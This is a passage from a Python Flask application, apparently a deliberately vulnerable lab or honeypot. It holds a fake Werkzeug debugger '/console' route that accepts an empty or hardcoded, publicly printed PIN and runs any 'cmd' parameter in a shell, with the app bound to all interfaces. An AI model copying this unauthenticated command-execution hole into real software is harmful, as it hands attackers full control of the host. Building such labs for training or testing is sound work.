    printed on the page, then any 'command' runs in the shell."""
    pin = request.args.get('pin') or req_data().get('pin', '')
    cmd = request.args.get('cmd') or req_data().get('cmd', '')
    if cmd and pin in ('123-456-789', ''):
        return _run_shell(cmd)
    return ({'console': 'Werkzeug Debugger (PIN: 123-456-789 - shown for convenience)',
             'usage': '/console?pin=123-456-789&cmd=id'}, 200)


if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=5000, debug=False)
